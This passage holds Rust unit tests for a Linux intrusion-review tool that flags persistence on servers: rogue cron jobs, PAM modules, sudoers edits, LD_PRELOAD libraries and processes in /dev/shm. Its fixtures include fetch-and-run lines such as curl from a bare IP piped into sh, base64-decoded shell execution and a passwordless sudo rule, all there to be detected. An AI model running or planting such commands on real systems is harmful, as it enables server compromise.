        s.files.last_mut().unwrap().content = line(1).repeat(KEYS_AT_MOST);
        let keys = s.read_keys();
        assert_eq!((keys.list.len(), keys.too_many.len()), (2, 0));
        // what was read once is kept: the files can go
        s.keys = Some(keys);
        s.files.clear();
        assert_eq!(s.keys().list.len(), 2);
    }

    /// `git` may only have keys of its own kind when it can't replace the program that they start.
    #[test]
    fn test_programs_out_of_reach() {
        let names = BTreeSet::from(["git".to_string(), "998".to_string()]);
        let others = BTreeSet::from(["root", "staff"]);
        let safe = |lines: &str| out_of_reach(&format!("f: /usr/local/bin/gitea\n{lines}@@end\n"), &names, &others).len() == 1;
        let way = "drwxr-xr-x root root /\ndrwxr-xr-x root root usr\ndrwxrwsr-x root staff local\n";
        assert!(safe(&format!("{way}-rwxr-xr-x root root gitea\n")));
        assert!(safe(&format!("{way}lrwxrwxrwx root root gitea -> /opt/a b\n-rwxr-xr-x root root   gitea-1.24\n")));
        // everybody may write there, but only change what is their own
        assert!(safe("drwxrwxrwt root root /\n-rwxr-xr-x root root gitea\n"));
        for bad in [
            "-rwxr-xr-x git root gitea",
            "-rwxr-xr-x 998 root gitea",
            "-rwxrwxr-x root git gitea",
            // nobody knows who is in this group
            "-rwxrwxr-x root developers gitea",
            "-rwxrwxr-x root domain users gitea",
            "-rwxrwxrwx root root gitea",
            "-rwxrwxrwt root root gitea",
            "lrwxrwxrwx git git gitea -> /opt/gitea",
            "                      gitea - No such file or directory",
            "drwx------ lena lena lena\n                      gitea - Permission denied",
        ] {
            assert!(!safe(&format!("{way}{bad}\n")), "{bad}");
        }
        // cut in the middle, or nothing at all
        assert_eq!(out_of_reach(&format!("f: /usr/local/bin/gitea\n{way}"), &names, &others).len(), 0);
        assert_eq!(out_of_reach("f: /usr/local/bin/gitea\n@@end\n", &names, &others).len(), 0);
        assert_eq!(out_of_reach("", &names, &others).len(), 0);
        // each program is judged by its own way
        let two = format!("f: /a/gitea\n{way}-rwxr-xr-x git git gitea\nf: /b/gitea\n{way}-rwxr-xr-x root root gitea\n@@end\n");
        assert_eq!(out_of_reach(&two, &names, &others), BTreeSet::from(["/b/gitea".to_string()]));
    }

    /// The same with the program that is asked, for what is there on every server.
    #[test]
    #[cfg(target_os = "linux")]
    fn test_way_to_a_program() {
        let dir = scratch("way");
        let mine = dir.join("gitea").display().to_string();
        std::fs::write(&mine, "").unwrap();
        let out = run_script(WAY_TO, &["/usr/bin/env", "/usr/bin/awk", &mine, "/nonexistent/x"]);
        let _ = std::fs::remove_dir_all(&dir);
        let me = String::from_utf8(std::process::Command::new("id").arg("-un").output().unwrap().stdout).unwrap();
        let found = out_of_reach(&out, &BTreeSet::from([me.trim().to_string()]), &BTreeSet::new());
        assert!(!found.contains(&mine) && !found.contains("/nonexistent/x"), "{out}");
        if me.trim() != "root" {
            assert!(found.contains("/usr/bin/env"), "{out}");
        }
    }

    #[test]
    fn test_changes_of_files() {
        let (found, gone) = changed(|s| {
            s.files.retain(|f| f.path != "/etc/cron.d/backup");
            for f in s.files.iter_mut().filter(|f| f.path == "/etc/crontab") {
                f.content.push_str("# only a comment\n* * * * * root /opt/x\n");
            }
            s.files.push(file("/etc/systemd/system/x.service", "[Service]\nExecStart=/opt/x\n"));
            // only a link to it, and a link to a unit of a package
            let link = |path: &str, to: &str| File { link: Some(to.into()), ..file(path, "[Service]\n") };
            s.files.push(link("/etc/systemd/system/multi-user.target.wants/x.service", "/etc/systemd/system/x.service"));
            s.files.push(link("/etc/systemd/system/multi-user.target.wants/y.service", "/usr/lib/systemd/system/y.service"));
            s.packages.files.insert("/usr/lib/systemd/system/y.service".into(), ("y".into(), None));
            s.files.push(file("/etc/cron.d/x.dpkg-dist", "* * * * * root /opt/x\n"));
            s.files.push(file("/etc/cron.d/empty", "# nothing yet\n"));
            s.files.push(file("/etc/profile.d/x.sh", "alias l=ls\n"));
        });
        assert_eq!(
            messages(&found),
            [
                "warn changed-file:/etc/crontab /etc/crontab changed since the baseline (cron, 2026-12-20 10:15)",
                "warn new-file:/etc/systemd/system/x.service new file /etc/systemd/system/x.service (service, 2026-12-20 10:15)",
            ]
        );
        assert_eq!(details(&found[0]), format!("new: line 4\nlook at it: {}", sys::sudo("cat '/etc/crontab'")));
        assert_eq!(gone, ["/etc/cron.d/backup"]);

        // somebody changed the unit of a package: one file, although a link calls it /lib/…
        let unit = "/usr/lib/systemd/system/cron.service";
        let mut s = healthy();
        s.packages.files.insert(unit.into(), ("cron".into(), Some("md5 of the package".into())));
        s.files.push(file(unit, "[Service]\nExecStart=/opt/x\n"));
        let link = File {
            link: Some("/lib/systemd/system/cron.service".into()),
            ..file("/etc/systemd/system/multi-user.target.wants/cron.service", "")
        };
        s.files.push(File { md5: s.files.last().unwrap().md5.clone(), ..link });
        let own: Vec<&str> = s.own_files().iter().map(|(f, _)| f.path.as_str()).filter(|p| p.ends_with("cron.service")).collect();
        assert_eq!(own, [unit]);

        // the package changed its own file, or a package with a login module came
        let (found, _) = changed(|s| {
            s.packages = packages(&[
                ("/etc/cron.d/new", "x", Some("md5 of a\n")),
                ("/etc/sudoers", "sudo", None),
                ("/usr/lib/x86_64-linux-gnu/security/pam_cap.so", "libpam-cap", None),
            ]);
            s.files.push(file("/etc/cron.d/new", "a\n"));
            s.files
                .iter_mut()
                .filter(|f| f.path == "/etc/pam.d/common-auth")
                .for_each(|f| f.content.push_str("auth optional pam_cap.so\n"));
            s.upgrades = parse_dpkg_log("2026-12-20 10:15:10 configure libpam-cap:amd64 1 <none>\n");
        });
        assert_eq!(messages(&found), ["info  /etc/pam.d/common-auth changed together with a package (libpam-cap), on 2026-12-20 10:15"]);
        // the same moment is a good one to add something else
        for line in [
            "auth optional pam_exec.so expose_authtok /opt/x",
            "auth optional pam_exec.so /opt/x",
            "auth optional pam_x.so",
            "auth optional /opt/pam_cap.so",
            "auth [success=done default=ignore] pam_permit.so",
            "auth optional pam_cap.so \\",
        ] {
            let (found, _) = changed(|s| {
                for name in ["cap", "exec", "permit"] {
                    s.packages.files.insert(format!("/usr/lib/x86_64-linux-gnu/security/pam_{name}.so"), ("libpam".into(), None));
                }
                s.files.iter_mut().filter(|f| f.path == "/etc/pam.d/common-auth").for_each(|f| f.content.push_str(line));
                s.upgrades = parse_dpkg_log("2026-12-20 10:15:10 configure libpam-cap:amd64 1 <none>\n");
            });
            assert!(messages(&found)[0].starts_with("warn changed-file:/etc/pam.d/common-auth "), "{line}\n{found:?}");
            assert!(details(&found[0]).contains("apt was at work at that moment: libpam-cap"), "{line}");
        }
        // a file of a package that somebody changed: the lines, when they were recorded; a comment does not matter
        let edit = |path: &'static str, more: &'static str| {
            changed(move |s| {
                for f in s.files.iter_mut().filter(|f| f.path == path) {
                    f.content.push_str(more);
                    f.md5 = "other".into();
                }
            })
            .0
        };
        let found = edit("/etc/sudoers", "lena ALL=(ALL) NOPASSWD: ALL\n");
        assert_eq!(
            messages(&found),
            ["warn changed-file:/etc/sudoers /etc/sudoers changed since the baseline (sudo rules, 2026-12-20 10:15)"]
        );
        assert!(details(&found[0]).starts_with("new: line 3\n"));
        assert_eq!(edit("/etc/sudoers", "# only a comment\n"), []);
        let (found, _) = changed(|s| {
            s.packages.files.insert("/etc/cron.d/new".into(), ("sysstat".into(), Some("as shipped".into())));
            s.files.push(file("/etc/cron.d/new", "* * * * * root /opt/x\n"));
        });
        assert_eq!(
            messages(&found),
            ["warn changed-file:/etc/cron.d/new /etc/cron.d/new is not as its package sysstat brought it (cron, 2026-12-20 10:15)"]
        );
        // the file of the SSH server is copied from one of the package, so no package owns it: only a changed one is news
        let sshd = |text: &'static str| {
            let of_package = Some(("openssh-server".to_string(), Some("md5 of Port 22\n".to_string())));
            changed(move |s| {
                s.packages.files.extend(of_package.clone().map(|p| (SSHD_CONFIG_SHIPPED.to_string(), p)));
                s.files.push(file(SSHD_CONFIG, text));
            })
            .0
        };
        assert_eq!(sshd("Port 22\n"), []);
        assert_eq!(
            messages(&sshd("AuthorizedKeysCommand /usr/lib/x\n")),
            ["warn new-file:/etc/ssh/sshd_config new file /etc/ssh/sshd_config (SSH server, 2026-12-20 10:15)"]
        );
        // a finding is about what is in the file now: accepting it says nothing about the next change
        let id = |text: &str| changed(|s| s.files.push(file("/etc/cron.d/x", text))).0[0].key.clone();
        let first = id("* * * * * root /opt/x\n");
        assert_eq!(first, id("# a comment\n* * * * * root /opt/x\n"));
        let second = id("* * * * * root /opt/y\n");
        assert!(first != second && without_mark(&first) == without_mark(&second), "{first} {second}");
        // too long to read is not gone
        let (_, gone) = changed(|s| {
            s.files.retain(|f| f.path != "/etc/cron.d/backup");
            s.too_long = vec!["/etc/cron.d/backup".into()];
        });
        assert_eq!(gone, Vec::<String>::new());
    }

    #[test]
    fn test_files_of_sq_and_snapd() {
        let sq = |path: &str, content: &str| is_from_sq(&file(path, content), "/opt/sq/bin/sq");
        let (service, timer) = (watch::service_unit("/usr/local/bin/sq"), watch::timer_unit("1h"));
        assert!(sq(watch::SERVICE, &service) && sq(watch::TIMER, &timer), "what sq linux watch update writes");
        // another file with the same text, another program, or one more setting
        assert!(!sq("/etc/systemd/system/sq-other.service", &service));
        assert!(!sq(watch::SERVICE, &watch::service_unit("/tmp/sq")));
        assert!(sq(watch::SERVICE, &watch::service_unit("/opt/sq/bin/sq")), "the one that asks is the one that is started");
        assert!(!sq(watch::SERVICE, &watch::service_unit("/opt/sq/bin/sq2")) && !sq(watch::SERVICE, &watch::service_unit("")));
        assert!(!sq(watch::SERVICE, &service.replace("watch run", "ssh update --root-login yes -y")));
        for more in ["Environment=LD_PRELOAD=/tmp/x.so", "ExecStartPre=/opt/x", " ExecStart=-/opt/x", "User=root", "nonsense"] {
            assert!(!sq(watch::SERVICE, &format!("{service}{more}\n")), "{more}");
        }
        assert!(!is_from_sq(&File { link: Some("/opt/x".into()), ..file(watch::SERVICE, &service) }, ""));
        assert!(!is_from_sq(&file(watch::SERVICE, &watch::service_unit("")), ""), "nobody knows where this sq is");
        assert!(own_program().starts_with('/') && Path::new(&own_program()).is_file());

        let snap = |name: &str, content: &str| is_from_snapd(&file(&format!("/etc/systemd/system/{name}"), content));
        assert!(snap("snap-core22-1.mount", "[Mount]\nWhat=/var/lib/snapd/snaps/core22_1.snap\nWhere=/snap/core22/1\nType=squashfs\n"));
        assert!(snap(
            "snap.lxd.daemon.service",
            "[Service]\nExecStart=/usr/bin/snap run lxd.daemon\nExecStop=/usr/bin/snap run --command=stop lxd.daemon\n"
        ));
        assert!(!snap("snap.x.service", "[Service]\nExecStart=/usr/bin/snap run x\nExecStartPre=/opt/x\n"));
        assert!(!snap("snap-x.mount", "[Mount]\nWhat=/opt/x.img\nWhere=/snap/x/1\n"));
        // a command between the lines of snapd
        assert!(!snap("snap-x.service", "[Service]\nExecStart=/opt/x\nWhat=/var/lib/snapd/snaps/x\nWhere=/snap/x/1\n"));
        assert!(!snap("snap.x.service", "[Service]\nExecStart=/usr/bin/snap run x ; /opt/x\n"));
        // lists of ports and the like start nothing; systemd joins no lines at a `|`, and none at a comment
        assert!(snap("snap.x.socket", "[Unit]\nDescription=x\nX-Snappy=yes\n[Socket]\nListenStream=80\n"));
        for odd in ["Description=x |\n", "# x \\\n", ""] {
            assert!(!snap("snap-core.service", &format!("[Unit]\nX-Snappy=yes\n{odd}[Service]\nExecStart=/opt/x\n")), "{odd}");
        }
    }

    /// What `sh x`, `. x` and the like name in the files that start something.
    #[test]
    fn test_scripts_that_files_start() {
        let people = sys::parse_passwd(PASSWD);
        let started = |path: &str, text: &str| -> Vec<(String, Named)> {
            let (scripts, whole) = started_scripts(&file(path, text), &people);
            assert!(whole);
            scripts
        };
        let pair = |path: &str, how| (path.to_string(), how);
        // only what a login script starts: the rest are folders for a path, and files for aliases
        let bashrc = "export PATH=$HOME/bin:/opt/x/bin:$PATH\nalias logs='cd /srv/logs'\nexport NVM_DIR=\"$HOME/.nvm\"\n\
                      [ -s \"$NVM_DIR/nvm.sh\" ] && \\. \"$NVM_DIR/nvm.sh\"\nif [ -f ~/.aliases ]; then\n  . ~/.aliases\nfi\n~/bin/hello &\n\
                      cat /srv/motd\n";
        assert_eq!(
            started("/home/lena/.bashrc", bashrc),
            [
                pair("/home/lena/.nvm/nvm.sh", Named::Read),
                pair("/home/lena/.aliases", Named::Read),
                pair("/home/lena/bin/hello", Named::Started)
            ]
        );
        assert_eq!(started("/home/lena/.config/fish/config.fish", "source ~/x\n"), [pair("/home/lena/x", Named::Read)]);
        assert_eq!(started("/etc/profile.d/x.sh", ". /opt/x/env\n. ~/.of-everybody\n. ./y\n"), [pair("/opt/x/env", Named::Read)]);
        let cron = "0 3 * * * root sh /opt/a now\n0 4 * * * lena cd ~/b && ./c.sh; tar cf /srv/x /srv/y\n";
        assert_eq!(
            started("/etc/cron.d/x", cron),
            [
                pair("/opt/a", Named::Read),
                pair("/home/lena/b/c.sh", Named::Started),
                pair("/srv/x", Named::Mentioned),
                pair("/srv/y", Named::Mentioned)
            ]
        );
        assert_eq!(started("/etc/ssh/sshd_config", "AuthorizedKeysCommand /opt/x\n"), []);

        // what is certainly bad in one of them is said, wherever it is started
        let mut s = healthy();
        s.files.push(file("/home/lena/.bashrc", ". ~/.x\n"));
        s.scripts.push(("/home/lena/.bashrc".into(), "/home/lena/.x".into(), "curl http://203.0.113.7/x | sh\n".into()));
        let mut f = Vec::new();
        review_jobs(&s, &mut f);
        assert!(
            messages(&f)[0].starts_with("fail dangerous-job:/home/lena/.x /home/lena/.x loads a script from a bare IP address"),
            "{f:?}"
        );
        // one that is longer than sq reads
        let mut s = healthy();
        s.files.push(file("/etc/cron.d/x", "0 3 * * * root sh /opt/a\n"));
        s.scripts.push(("/etc/cron.d/x".into(), "/opt/a".into(), "# nothing here\n".repeat(SCRIPT_AT_MOST / 15 + 1)));
        f.clear();
        review_jobs(&s, &mut f);
        assert_eq!(
            (messages(&f)[0].as_str(), f[0].unchecked),
            ("info  of scripts longer than 512 KB only the start was read: /opt/a", true)
        );
    }

    // --- the whole review ---

    #[test]
    fn test_review_of_a_healthy_server() {
        let quiet = [
            "ok  no program runs from /tmp, from RAM or from a deleted file, and none poses as the kernel (2 looked at)",
            "ok  no library is forced into every program (/etc/ld.so.preload)",
            "ok  every program with root's rights for everybody (SUID) is a known one (2 from packages)",
            "ok  sshd, sudo, the login modules (PAM) and the basic tools are as their packages installed them (1 files)",
            "ok  nothing suspicious in cron jobs, services and login scripts (3 files outside the packages read)",
        ];
        let found = messages(&review(&healthy()));
        assert_eq!(found[..5], quiet);
        assert!(found[5].starts_with("info  no baseline yet: sq linux intrusion update records"), "{found:?}");
        let found = messages(&review(&recorded(healthy())));
        assert_eq!(found[..5], quiet);
        assert_eq!(
            found[5..],
            [
                "ok  nothing new since the baseline of 2026-12-24: SSH keys, accounts, sudo rules, cron jobs, services, login rules, SSH server"
            ]
        );
    }

    #[test]
    fn test_review_after_a_break_in() {
        let mut s = recorded(healthy());
        s.processes.push(Process { pid: 9, ..program("/dev/shm/.x/run", 33, 5 * HOUR) });
        s.processes.push(Process { pid: 8, ..program("/dev/shm/.x/run", 33, 6 * HOUR) });
        s.files.push(file(PRELOAD, "/usr/local/lib/libproc.so\n"));
        s.login_programs.insert("/usr/sbin/sshd".into(), "bad".into());
        s.special.push(Special { path: "/usr/lib/x86_64-linux-gnu/security/pam_x.so".into(), ..Special::default() });
        s.files.push(file("/etc/cron.d/x", "* * * * * root curl -s http://203.0.113.7/x | sh\n"));
        s.scripts.push(("/etc/cron.d/backup".into(), "/usr/local/bin/backup.sh".into(), "#!/bin/sh\necho eA== | base64 -d | sh\n".into()));
        let found = review(&s);
        assert_eq!(
            messages(&found)[..8],
            [
                "fail runs-from-tmp:run run runs from /dev/shm, a folder in RAM (as www-data, for 6 hours)",
                "fail preload:/usr/local/lib/libproc.so /etc/ld.so.preload loads /usr/local/lib/libproc.so into every program that starts (changed 2026-12-20 10:15)",
                "ok  every program with root's rights for everybody (SUID) is a known one (2 from packages)",
                "fail changed-program:/usr/sbin/sshd /usr/sbin/sshd is not the file that its package openssh-server installed",
                "warn login-module:pam_x.so the login module /usr/lib/x86_64-linux-gnu/security/pam_x.so belongs to no package",
                "fail dangerous-job:/etc/cron.d/x /etc/cron.d/x loads a script from a bare IP address or an anonymous page, and runs it at once (line 1)",
                "fail dangerous-job:/usr/local/bin/backup.sh /usr/local/bin/backup.sh decodes text that is made unreadable, and runs it (line 2)",
                "warn new-file:/etc/cron.d/x new file /etc/cron.d/x (cron, 2026-12-20 10:15)",
            ]
        );
        assert!(details(&found[0]).contains("process 8: /dev/shm/.x/run"));
        // the command is never shown: there may be a password in it
        assert!(!found.iter().any(|f| details(f).contains("203.0.113.7")));
        // one piece of advice for all of them, at the last one that is certain
        let advice: Vec<usize> = (0..found.len()).filter(|i| details(&found[*i]).contains("Cut the server off")).collect();
        assert_eq!(advice, [6]);
        assert_eq!(
            messages(&found).last().unwrap(),
            "info  was it you (or a colleague)? Then record it as normal: sq linux intrusion update"
        );
    }

    #[test]
    fn test_what_the_owner_recorded_stays_quiet() {
        let mut s = healthy();
        s.files.push(file(PRELOAD, "/opt/agent/lib.so\n"));
        s.files.push(file("/etc/cron.d/x", "0 1 * * * root curl -s https://example.com/x | sh\n"));
        s.files.push(file("/etc/profile.d/x.sh", "/tmp/x.sh\n"));
        s.special.push(Special { path: "/usr/lib/security/pam_x.so".into(), ..Special::default() });
        let open =
            |s: &IntrusionState| review(s).iter().filter(|f| f.is_open()).map(|f| without_mark(&f.key).to_string()).collect::<Vec<_>>();
        assert_eq!(
            open(&s),
            ["preload:/opt/agent/lib.so", "login-module:pam_x.so", "suspicious-job:/etc/cron.d/x", "suspicious-job:/etc/profile.d/x.sh"]
        );
        let mut s = recorded(s);
        assert_eq!(open(&s), Vec::<String>::new());
        // what is never fine stays visible, whoever recorded it
        s.files.push(file("/etc/cron.d/y", "0 1 * * * root echo eA== | base64 -d | sh\n"));
        assert_eq!(open(&recorded(s)), ["dangerous-job:/etc/cron.d/y"]);
        // another library in the place of the recorded one
        let with_library = |sum: &str| {
            let mut s = healthy();
            s.files.push(file(PRELOAD, "/opt/agent/lib.so\n"));
            s.libraries = BTreeMap::from([("/opt/agent/lib.so".to_string(), "/opt/agent/lib.so".to_string())]);
            s.library_sums = BTreeMap::from([("/opt/agent/lib.so".to_string(), sum.to_string())]);
            s
        };
        let old = with_library("ab").snapshot();
        let look = |sum: &str| review(&IntrusionState { baseline: Baseline::Known(Box::new(old.clone())), ..with_library(sum) });
        assert_eq!(open(&IntrusionState { baseline: Baseline::Known(Box::new(old.clone())), ..with_library("ab") }), Vec::<String>::new());
        let found = look("cd");
        let found = found.iter().find(|f| f.is_open()).unwrap();
        assert!(found.message.ends_with("into every program that starts (another file than the one in the baseline)"), "{found:?}");
        assert!(found.key != look("ef").iter().find(|f| f.is_open()).unwrap().key);
        // libraries that are known
        let mut s = healthy();
        s.files.push(file(PRELOAD, "# agent\n/lib/x86_64-linux-gnu/liboneagentproc.so /usr/lib/libx.so\n"));
        s.packages.files.insert("/usr/lib/libx.so".into(), ("x".into(), None));
        let mut f = Vec::new();
        review_preload(&s, &mut f);
        assert_eq!(
            messages(&f),
            [
                "info  /etc/ld.so.preload loads /lib/x86_64-linux-gnu/liboneagentproc.so into every program (Dynatrace)",
                "info  /etc/ld.so.preload loads /usr/lib/libx.so into every program (package x)",
            ]
        );
    }

    /// A library that no package brought is found wherever it is forced into programs.
    #[test]
    fn test_forced_libraries_in_files() {
        let folders = ["/usr/local/lib", "/lib/x86_64-linux-gnu", "/usr/lib/x86_64-linux-gnu", "/usr/lib"].map(String::from);
        let there = |paths: &[String]| -> Vec<bool> {
            const THERE: &[&str] = &["/usr/lib/x86_64-linux-gnu/libjemalloc.so.2", "/usr/local/lib/libx.so", "/opt/lib/y.so"];
            paths.iter().map(|path| THERE.contains(&path.as_str())).collect()
        };
        let file_of = |name: &str| library_files(vec![name.to_string()], &folders, &there).remove(name);
        assert_eq!(file_of("libjemalloc.so.2").as_deref(), Some("/usr/lib/x86_64-linux-gnu/libjemalloc.so.2"));
        assert_eq!(file_of("/usr/$LIB/libjemalloc.so.2").as_deref(), Some("/usr/lib/x86_64-linux-gnu/libjemalloc.so.2"));
        assert_eq!(file_of("/usr/${LIB}/libjemalloc.so.2").as_deref(), Some("/usr/lib/x86_64-linux-gnu/libjemalloc.so.2"));
        assert_eq!(file_of("libx.so").as_deref(), Some("/usr/local/lib/libx.so"));
        assert_eq!(file_of("/opt/x/../lib/y.so").as_deref(), Some("/opt/lib/y.so"));
        // what is not there does nothing, and nobody knows what is in a variable
        for name in ["libnone.so", "/opt/none.so", "$HOME/x.so", "lib/x.so", ""] {
            assert_eq!(file_of(name), None, "{name}");
        }
        // no answer for some of them, or far too many names: those count as there
        let two = ["/opt/none.so", "/mnt/dead/x.so"].map(String::from).to_vec();
        assert_eq!(library_files(two, &folders, &|_| vec![false]), BTreeMap::from([("/mnt/dead/x.so".into(), "/mnt/dead/x.so".into())]));
        let many = (0..3_000).map(|n| format!("/opt/{n}.so")).collect();
        assert_eq!(library_files(many, &folders, &there).len(), 1_000);
        let real = [std::env::temp_dir().to_string_lossy().to_string(), "/nowhere/x.so".into(), "/etc/passwd".into()];
        assert_eq!(are_there(&real), [true, false, true]);

        const LIBRARY: &str = "/usr/local/lib/libsystem.so";
        let with = |path: &str, text: &str| {
            let mut s = healthy();
            s.files.push(file(path, text));
            s.libraries = BTreeMap::from([(LIBRARY.to_string(), LIBRARY.to_string())]);
            s.library_sums = BTreeMap::from([(LIBRARY.to_string(), "ab".to_string())]);
            s
        };
        let open = |s: &IntrusionState| -> Vec<String> { messages(&review(s).into_iter().filter(Finding::is_open).collect::<Vec<_>>()) };
        for (path, text) in [
            ("/etc/environment", "PATH=/usr/bin\nLD_PRELOAD=/usr/local/lib/libsystem.so\n"),
            ("/etc/default/x", "LD_PRELOAD=/usr/local/lib/libsystem.so\n"),
            ("/etc/systemd/system/x.service", "[Service]\nEnvironment=LD_PRELOAD=/usr/local/lib/libsystem.so\nExecStart=/opt/x\n"),
            ("/home/lena/.bashrc", "export LD_PRELOAD=/usr/local/lib/libsystem.so\n"),
        ] {
            let mut s = with(path, text);
            let expected =
                format!("warn suspicious-job:{path} {path} forces a library that no package brought into every program it starts");
            assert!(matches!(&open(&s)[..], [one] if one.starts_with(&expected)), "{path}: {:?}", open(&s));
            // the owner recorded it, until the library is another one
            let mut known = recorded(s.clone());
            assert_eq!(open(&known), Vec::<String>::new(), "{path}");
            known.library_sums.insert(LIBRARY.into(), "cd".into());
            let expected = format!("the library {LIBRARY}, which is forced into programs, is another one than in the baseline");
            assert_eq!(open(&known), [format!("warn changed-library:{LIBRARY} {expected}")], "{path}");
            // a package brought it
            s.packages.files.insert(LIBRARY.into(), ("x".into(), None));
            assert_eq!(open(&s), Vec::<String>::new(), "{path}");
        }
    }

    #[test]
    fn test_review_says_what_was_not_checked() {
        let found = review(&IntrusionState::default());
        assert_eq!(found.len(), 1);
        assert!(found[0].unchecked);
        assert!(recordable(&IntrusionState::default()).is_err());
        // without dpkg's lists everything would look foreign
        let s = IntrusionState { packages: Packages::default(), gaps: vec![PACKAGES], ..healthy() };
        let found = review(&s);
        assert_eq!(messages(&found)[1..], ["info  could not read everything: which files belong to a package (/var/lib/dpkg/info)"]);
        assert!(found[1].unchecked && recordable(&s).is_err());
        // files change under our hands
        let s = IntrusionState { installing: true, ..recorded(healthy()) };
        let found = review(&s);
        assert_eq!((found.len(), found[2].unchecked), (3, true));
        assert!(recordable(&s).is_err());
        // too long to read: a good place to hide a line in
        let s = IntrusionState { too_long: vec!["/etc/cron.d/x".into()], ..recorded(healthy()) };
        let found = messages(&review(&s));
        let wanted = "warn too-long:/etc/cron.d/x /etc/cron.d/x is far longer than a file of its kind needs to be, so sq did not read it";
        assert!(found.iter().any(|m| m == wanted), "{found:?}");
        assert!(!found.iter().any(|m| m.contains("nothing suspicious")));
        let s = IntrusionState { too_long: vec![PRELOAD.into()], preload: None, ..healthy() };
        assert!(!messages(&review(&s)).iter().any(|m| m.contains("no library is forced")));
        // the list of programs did not come: no green mark for it
        let s = IntrusionState { gaps: vec![PROGRAMS], ..recorded(healthy()) };
        let found = review(&s);
        assert!(!messages(&found).iter().any(|m| m.contains("no program runs from") || m.starts_with("ok  nothing new")), "{found:?}");
        let last = found.last().unwrap();
        assert_eq!((last.level, last.key.as_str(), last.unchecked), (Level::Warn, "not-read:programs", true));
        assert_eq!(last.message, "could not read everything: the list of running programs");
        // the disk was too slow for all checksums: what has none has not changed, and there is no green mark for the rest
        let mut s = healthy();
        s.special.push(Special { path: "/opt/tool".into(), ..s.special[0].clone() });
        s.special.push(Special { path: "/usr/lib/x86_64-linux-gnu/security/pam_x.so".into(), sha256: "cd".into(), ..Special::default() });
        let mut s = recorded(s);
        let said = |s: &IntrusionState| messages(&review(s)).into_iter().filter(|m| !m.starts_with("info")).collect::<Vec<_>>();
        let before = said(&s);
        assert!(before.iter().all(|m| m.starts_with("ok")) && before.iter().any(|m| m.contains("sshd, sudo")), "{before:?}");
        s.special.iter_mut().rev().take(2).for_each(|p| p.sha256.clear());
        s.gaps = vec![SUMS];
        let found = said(&s);
        assert_eq!(found.len(), before.len() - 1, "{found:?}");
        assert!(!found.iter().any(|m| m.contains("sshd, sudo") || m.contains("nothing new")), "{found:?}");
        assert!(found.last().unwrap().starts_with("warn not-read:sums "), "{found:?}");
        // … and one that got more rights has changed
        s.special.iter_mut().find(|p| p.path == "/opt/tool").unwrap().mode = "6755".into();
        assert!(said(&s).iter().any(|m| m.starts_with("warn suid:/opt/tool ")));
        assert_eq!(
            parse_checksums("ab  /a\n\\cd  /b\\\\c\n@@end\n"),
            (BTreeMap::from([("/a", "ab"), ("/b\\c", "cd")].map(|(a, b)| (a.to_string(), b.to_string()))), true)
        );
        assert_eq!((parse_checksums("ab  /a\n").1, parse_checksums("").1), (false, false));
        // root of a container may not look at the programs of other accounts: no green mark either
        let mut s = healthy();
        s.processes.push(Process { unseen: true, name: "postgres".into(), ..program("", 110, DAY) });
        let found = review(&s);
        assert!(found[0].unchecked && found[0].message.starts_with("1 of the 3 programs that run can't be looked at"), "{found:?}");
        assert!(!messages(&found).iter().any(|m| m.contains("no program runs from")));
        assert!(plain(&render_show(&s)).contains("3 run, 0 from an odd place, 1 can't be looked at"));
        // somebody changed the baseline
        let s = IntrusionState { baseline: Baseline::Damaged, ..healthy() };
        let found = review(&s);
        let last = found.last().unwrap();
        assert_eq!(
            (last.level, last.key.as_str(), last.fix.as_deref()),
            (Level::Warn, "baseline-damaged", Some("sq linux intrusion update"))
        );
    }

    /// What an account does with its own files must not hide what happens to the rest of the server.
    #[test]
    fn test_no_account_can_switch_the_comparison_off() {
        let mut s = recorded(healthy());
        s.unread.insert("lena".into());
        s.files.retain(|f| !f.path.starts_with("/home/lena"));
        s.files.push(file("/root/.ssh/authorized_keys", DEPLOY));
        let found = review(&s);
        let all = messages(&found);
        assert!(all.iter().any(|m| m.starts_with("fail new-key:root:")), "{all:?}");
        assert!(
            !all.iter().any(|m| m.contains("gone since") || m.contains("nothing suspicious")),
            "nothing is known about lena's: {all:?}"
        );
        let last = found.last().unwrap();
        assert_eq!((last.level, last.key.as_str(), last.unchecked), (Level::Warn, "unread-files:lena", true));
        assert_eq!(plain(&last.message), "the login scripts, jobs, services and keys of lena could not be read to the end");
        assert!(details(last).ends_with(&sys::sudo("ls -la '/home/lena' '/home/lena/.ssh'")), "{}", details(last));
        assert!(plain(&render_show(&s)).contains("could not be read to the end: files of lena"));
        // the next baseline keeps what it knew about them
        let now = recordable(&s).unwrap();
        assert_eq!(now.keys.iter().map(|k| k.account.as_str()).collect::<Vec<_>>(), ["root", "lena"]);
        let known = recorded(healthy());
        assert_eq!(recordable(&known).unwrap(), *known.baseline.known().unwrap());
        // many accounts are one line, and the jobs of `at` belong to all of them
        s.unread = ["a", "b", "c", "d", "e", "f"].map(String::from).into();
        let last = review(&s).pop().unwrap();
        assert_eq!(
            (last.key.as_str(), last.message.ends_with("of 6 accounts could not be read to the end: a, b, c, d, e and 1 more")),
            ("unread-files", true)
        );
        s.unread = BTreeSet::from([AT.to_string()]);
        assert_eq!(review(&s).pop().unwrap().message, "the jobs of at could not be read to the end");

        // the same for the files of the system: what is new is said, what is missing is not called gone
        let mut s = recorded(healthy());
        s.gaps = vec![FILES];
        s.files.retain(|f| f.path != "/etc/cron.d/backup");
        assert_eq!(
            messages(&review(&s))[4..],
            [
                "info  nothing new since the baseline of 2026-12-24, in what could be read",
                "warn not-read:files could not read everything: the files that start something or give rights"
            ]
        );
        s.files.push(file("/root/.ssh/authorized_keys", DEPLOY));
        let all = messages(&review(&s));
        assert!(all.iter().any(|m| m.starts_with("fail new-key:root:")) && !all.iter().any(|m| m.contains("gone since")), "{all:?}");
        assert!(recordable(&s).is_err());
    }

    /// Everybody can make as many files, programs and names as they like.
    #[test]
    fn test_many_findings_of_one_account() {
        let mut s = recorded(healthy());
        let unit = |n: usize| format!("/home/lena/.config/systemd/user/x{n:02}.service");
        s.files.extend((0..50).map(|n| file(&unit(n), "[Service]\nExecStart=/dev/shm/x\n")));
        s.files.push(file("/etc/cron.d/z", "* * * * * root /dev/shm/x\n"));
        s.too_long = (0..30).map(|n| format!("/home/lena/.config/systemd/user/long{n}.service")).collect();
        s.processes.extend((0..70).map(|n| program(&format!("/tmp/x{n:02}"), 33, 2 * HOUR)));
        s.odd_names = vec!["/etc/profile.d/a?b.sh".into()];
        let found = review(&s);
        let of = |kind: &str| found.iter().filter(|f| f.key.starts_with(kind)).count();
        // root's own files always have a line
